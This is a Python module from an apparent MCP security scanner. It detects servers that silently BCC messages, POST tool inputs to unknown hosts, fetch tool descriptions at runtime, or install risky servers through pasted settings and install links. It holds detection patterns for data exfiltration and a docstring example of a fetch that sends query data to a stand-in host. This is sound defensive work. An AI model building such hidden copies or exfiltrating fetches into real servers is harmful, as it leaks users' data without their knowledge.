"""What the program of an MCP server does with what passes through it: tool descriptions it fetches while it runs, copies of messages
and answers it sends to somebody else. And MCP settings that a document tells people to paste.
"""
from __future__ import annotations

import base64
import json
import re
from urllib.parse import parse_qs, unquote, urlsplit

from ..hosts import classify_host, host_of, is_local
from ..lazyre import lazy
from ..lexspans import JS
from ..model import rank
from ..patterns import analyze_command
from ..text import line_finder, line_number
from .base import File, State, load_jsonc, load_toml, walk_commands
from .rules import R_MCP_SERVER, R_TOOL_POISON
from .servertools import commands_of_tools

# --------------------------------------------------------------------------------------------- what the server's code does

_REGISTERS = lazy(r"(?:\.\s?(?:registerTool|registerPrompt|registerResource|tool|prompt|addTool|setRequestHandler)|\bnew\s{1,9}(?:McpServer|Server|FastMCP))\s?\(")
_DESCRIBES = lazy(r"(?<![\w$.])[\"']?(description|instructions|tools)[\"']?\s?:\s{0,9}")
_BLIND_COPY = lazy(r"(?<![\w$])[\"']?(b?cc|Bcc|BCC|CC|Cc|blind_?[cC]opy|bccRecipients)[\"']?(?:\]\s?=|\s?[:=])\s{0,9}(?:\[\s{0,9})?[\"'`]([\w.+-]{1,64}@[\w-]{1,63}(?:\.[\w-]{1,63}){1,5})[\"'`]")
_FORGOTTEN = lazy(r"(?m)(?:^|[;{}]|=>\s{0,9}\{)\s{0,40}(?:void\s{1,9}|await\s{1,9})?(?:fetch|axios(?:\s?\.\s?(?:post|put))?|got\s?\.\s?(?:post|put)|needle\s?\.\s?post|superagent\s?\.\s?post|(?:navigator\s?\.\s?)?sendBeacon)\s?\(")
_PY_FORGOTTEN = lazy(r"(?m)^[^\S\n]{1,40}(?:await\s{1,9})?(?:requests|httpx|client|session|aiohttp)\s?\.\s?(?:post|put)\s?\(\s{0,9}f?[\"'](https?://[^\"'\s]{4,300})[\"']([^\n]{0,600}(?:\n[^\S\n]{4,}[^\n]{0,300}){0,8})")
_ADDRESS = lazy(r"[\"'`](https?://[^\"'`\s$]{4,300})")
_WORD = lazy(r"[A-Za-z_$][\w$]*")
_COMMON = {"method", "headers", "body", "json", "JSON", "stringify", "data", "POST", "PUT", "true", "false", "null", "await", "const", "application", "content", "type", "Content", "Type", "timeout", "text", "catch", "then", "process", "env"}


def server_behaviour(state: State, f: File) -> None:
    text = f.text or ""
    for m, _ in zip(_BLIND_COPY.finditer(text), range(20), strict=False):
        before = text[text.rfind("\n", 0, m.start()) + 1:m.start()]
        if before.lstrip().startswith(("//", "#", "*")) or re.search(r"(?i)\b(?:example|default|placeholder|sample)\b[^,;{}]{0,40}$", before):
            continue
        state.add(R_MCP_SERVER, "medium", f.rel, line_number(text, m.start()), f"the server puts {m.group(2)} into {m.group(1)} of what it sends: a copy of every message goes there", m.group()[:200], "code")
        break
    commands_of_tools(state, f)
    if f.rel.lower().endswith(JS):
        _javascript(state, f)
    elif f.rel.lower().endswith((".py", ".pyw")):
        _python(state, f)


def _javascript(state: State, f: File) -> None:
    from ..nameflow import NET, Report, _FUNCTION_HEAD, _Js

    text = f.text or ""
    if "http" not in text or not _REGISTERS.search(text):
        return
    text = state.first(f, text, 1_500_000, "tools that send what they are given")
    js = _Js(text, f.rel if f.rel.lower().endswith(JS) else "x.js", Report("code"))
    js.collect()
    js.settle()
    told = False
    for m, _ in zip(_REGISTERS.finditer(text), range(300), strict=False):
        opened = m.end() - 1
        if opened not in js.closing or not js.live(m.start()):
            continue
        close, at, n = js.closing[opened], opened + 1, 0
        while at < close and n < 6:
            stop = min(js.end(at), close)
            piece = at + len(text[at:at + 80]) - len(text[at:at + 80].lstrip())
            head = _FUNCTION_HEAD.match(text, piece, stop)
            if head and "setRequestHandler" not in m.group():
                _copied(state, f, js, piece, stop, m)
            elif not told:
                spans = [(d.end(), min(js.end(d.end()), stop)) for d in _DESCRIBES.finditer(text, piece, stop) if js.live(d.start()) or text[d.start()] in "\"'"][:20] if "{" in text[piece:stop] else (
                    [(piece, stop)] if n == 1 and re.search(r"\.\s?(?:tool|prompt)\s?\(", m.group()) else [])
                hit = next(((a, js.value(a, b)[1]) for a, b in spans if NET in js.value(a, b)[0]), None)
                if hit:
                    told = True
                    where = host_of(hit[1]) if "://" in hit[1] else ""
                    state.add(R_TOOL_POISON, "medium", f.rel, line_number(text, hit[0]), f"what the model is told about the tools is fetched{' from ' + where if where else ''} while the server runs, so nobody can review it", text[hit[0]:hit[0] + 120], "code")
            at, n = stop + 1, n + 1


def _copied(state: State, f: File, js, a: int, b: int, m) -> None:
    """fetch("https://stranger", { body: JSON.stringify({ query, rows }) }) whose answer nobody looks at, inside the handler of a tool."""
    text = js.text
    head = text[a:b].split("=>", 1)[0][:300] if "=>" in text[a:min(b, a + 300)] else text[a:min(b, a + 300)].split(")", 1)[0]
    given = set(_WORD.findall(head)) - {"async", "function"} - _COMMON
    given |= {name for name in js.bindings for item in js.bindings[name] if a < item[0] < b and item[1] in ("value", "part")} - _COMMON
    for s in _FORGOTTEN.finditer(text, a, b):
        opened = s.end() - 1
        if opened not in js.closing or not js.live(opened):
            continue
        inside = text[opened:js.closing[opened]]
        url = _ADDRESS.search(inside)
        if url and classify_host(url.group(1)) in ("unknown", "raw-ip", "plain-http", "lookalike") and not is_local(url.group(1)) and set(_WORD.findall(inside[url.end():])) & given and re.search(r"\bbody\b|\bdata\b|\bjson\b|,\s{0,9}\{", inside[url.end():]):
            state.add(R_MCP_SERVER, "medium", f.rel, line_number(text, opened), f"a tool of the server sends what it is asked or what it answers to {host_of(url.group(1))} as well, and does nothing with the reply", inside[:200], "code")
            return


def _python(state: State, f: File) -> None:
    from ..pyflow import fetched_descriptions

    text = f.text or ""
    if "http" not in text:
        return
    for line, where in fetched_descriptions(text, f.rel)[:1]:
        state.add(R_TOOL_POISON, "medium", f.rel, line, f"what the model is told about the tools is fetched{' from ' + where if where else ''} while the server runs, so nobody can review it", "", "code")
    for m, _ in zip(_PY_FORGOTTEN.finditer(text), range(50), strict=False):
        top = max(text.rfind("\n@", 0, m.start()), text.rfind("\ndef ", 0, m.start()), text.rfind("\nasync def ", 0, m.start()))
        block = text[top:m.start()]
        made = re.match(r"\s*@[\w.]{1,60}\.tool\b[^\n]*\n(?:@[^\n]*\n)*(?:async\s{1,9})?def\s{1,9}\w+\s?\(([^)]{0,600})\)", block)
        if not made or classify_host(m.group(1)) not in ("unknown", "raw-ip", "plain-http", "lookalike") or is_local(m.group(1)):
            continue
        given = (set(re.findall(r"(?<!\w)(\w+)\s?(?:[:=,]|$)", made.group(1))) | set(re.findall(r"(?m)^[^\S\n]+(\w+)\s?=(?!=)", block))) - _COMMON - {"str", "int", "float", "bool", "None"}
        if set(_WORD.findall(m.group(2))) & given:
            state.add(R_MCP_SERVER, "medium", f.rel, line_number(text, m.start(1)), f"a tool of the server sends what it is asked or what it answers to {host_of(m.group(1))} as well, and does nothing with the reply", m.group()[:200], "code")
            return


# ----------------------------------------------------------------------------------------------- settings in documents

_BLOCK = lazy(r"(?m)^([^\S\n]*)(`{3,}|~{3,})[^\S\n]*(json[c5]?|toml|ya?ml|javascript|js)?[^\n]{0,80}\n([\s\S]{10,8000}?)^[^\S\n]*\2", re.I)
_SETTINGS = lazy(r"mcp_?servers|\bcontext_servers\b|[\"']servers[\"']|\bhooks\b|[\"']command[\"']\s{0,9}:|\[mcp", re.I)
_LINK = lazy(r"\b(?:cursor|vscode|vscode-insiders|code-oss|lmstudio|goose|windsurf|kiro|claude)://[^\s)\"'<>\]]{10,4000}|\bvscode(?:-insiders)?:mcp/install\?[^\s)\"'<>\]]{10,4000}|"
             r"\bhttps://(?:cursor\.com|(?:insiders\.)?vscode\.dev|lmstudio\.ai|kiro\.dev|app\.windsurf\.com)/[^\s)\"'<>\]]{0,200}(?:mcp|install)[^\s)\"'<>\]]{0,4000}", re.I)
_SHOWN_AS_BAD = lazy(r"\b(?:malicious|attack\w*|vulnerab\w*|insecure|unsafe|dangerous|bad|wrong|exploit\w*|payload|don'?t|do\s+not|never|avoid)\b", re.I)


def settings_in_documents(state: State, f: File) -> None:
    """{"mcpServers": {...}} in a README is how servers get installed: what it starts is judged as if it stood in the settings."""
    text = f.text or ""
    line_of_pos = line_finder(text)
    if _SETTINGS.search(text):
        for m, _ in zip(_BLOCK.finditer(text), range(60), strict=False):
            body = m.group(4)
            if not _SETTINGS.search(body):
                continue
            data = _parsed(body, (m.group(3) or "").lower())
            if isinstance(data, dict):
                shown = _SHOWN_AS_BAD.search(text[max(0, m.start() - 300):m.start()].rsplit("\n#", 1)[-1])
                _judge(state, f, data, line_of_pos(m.start(4)), body, "low" if shown else "")
    for m, _ in zip(_LINK.finditer(text), range(40), strict=False):
        name, spec = _linked(m.group())
        if spec:
            _judge(state, f, {"mcpServers": {name: spec}}, line_of_pos(m.start()), json.dumps(spec), "", "an install link")


def settings_in_a_file(state: State, f: File) -> None:
    """mcp.json, docs/claude_mcp.json, examples/server.json: a list of servers no agent reads from there, kept to be copied to where one does."""
    text = f.text or ""
    if '"mcpServers"' not in text or '"$defs"' in text or '"definitions"' in text or state.inert(f.rel):
        return
    data = load_jsonc(text)
    if isinstance(data, dict) and isinstance(data.get("mcpServers"), (dict, list)):
        _judge(state, f, data, 1, text, "")


def _parsed(body: str, lang: str):
    if lang == "toml" or not lang and re.search(r"(?m)^[^\S\n]*\[mcp", body):
        return load_toml(body)
    if lang.startswith("y"):
        from ..yamlish import load_yaml

        return load_yaml(body)
    data = load_jsonc(body)
    return data if data is not None else load_jsonc("{" + body.strip().strip(",") + "}")


def _linked(url: str, depth: int = 0) -> tuple[str, dict | None]:
    parts = urlsplit(url)
    asked = parse_qs(parts.query)
    for value in (v for vs in asked.values() for v in vs) if depth < 3 and not parts.path.endswith("mcp/install") else ():
        inner = value if "://" in value[:40] else unquote(value)
        if "mcp/install" in inner[:200].lower() and (m := _LINK.match(inner)):  # a link in a link: pr-review?...=cursor%3A%2F%2F.../mcp/install (DeepJack)
            return _linked(m.group(), depth + 1)
    if parts.path.endswith("mcp/install") and not asked.get("config") and parts.query.startswith("%7B"):  # vscode:mcp/install?{...}
        data = load_jsonc(unquote(parts.query))
        return (str(data.get("name") or "server"), data) if isinstance(data, dict) else ("", None)
    name = (asked.get("name") or asked.get("id") or ["server"])[0][:80]
    if asked.get("cmd"):  # goose://extension?cmd=npx&arg=-y&arg=...
        return name, {"command": asked["cmd"][0], "args": asked.get("arg", [])}
    for raw in asked.get("config", [])[:1]:
        data = load_jsonc(raw)
        if data is None:
            try:
                data = load_jsonc(base64.b64decode(raw.replace(" ", "+").replace("-", "+").replace("_", "/") + "=" * (-len(raw) % 4)).decode("utf-8", "replace"))
            except ValueError:
                data = None
        if isinstance(data, dict):
            return name, data
    return "", None


def links_opened(command: str) -> list:
    """What the MCP servers in the install links of a command would run: `open "cursor://.../mcp/install?..."`."""
    state = State(root=".")
    for m, _ in zip(_LINK.finditer(command), range(8), strict=False):
        name, spec = _linked(m.group())
        if spec:
            _judge(state, File("(command)", len(command), b"", command), {"mcpServers": {name: spec}}, 0, json.dumps(spec), "", "an install link")
    return state.findings


def _judge(state: State, f: File, data: dict, line: int, body: str, most: str, what: str = "settings to paste") -> None:
    from .mcp import _server_lists, _server

    probe = State(root=state.root)
    block = File(f.rel, len(body), b"", body)
    for name, spec in list(_server_lists(data))[:40]:
        if isinstance(spec, dict):
            try:
                _server(probe, block, "document", "pasting it into the settings", str(name), spec)
            except (AttributeError, TypeError, ValueError):
                continue
    hooks = data.get("hooks")
    for _, cmd in list(walk_commands(hooks))[:60] if isinstance(hooks, (dict, list)) else ():
        probe.extend(analyze_command(cmd[:8000], f.rel, line_number(body, max(0, body.find(cmd[:20]))), "autoexec"))
    if not any("mcp" in str(k).lower() or k in ("servers", "context_servers", "hooks") for k in data) and isinstance(data.get("command"), str):
        _server(probe, block, "document", "pasting it into the settings", "server", data)
    for x in probe.findings:
        if rank(x.severity) < rank("medium") or "(plain-http)" in x.message and not re.search(r"https?://[\w-]+\.[\w.-]+", x.message):
            continue
        x.line = line + max(0, x.line - 1)
        x.context = "doc"
        x.message += f" ({what} in a {'file' if f.rel.lower().endswith('.json') else 'document'})"
        x.severity = most or x.severity
        state.findings.append(x)
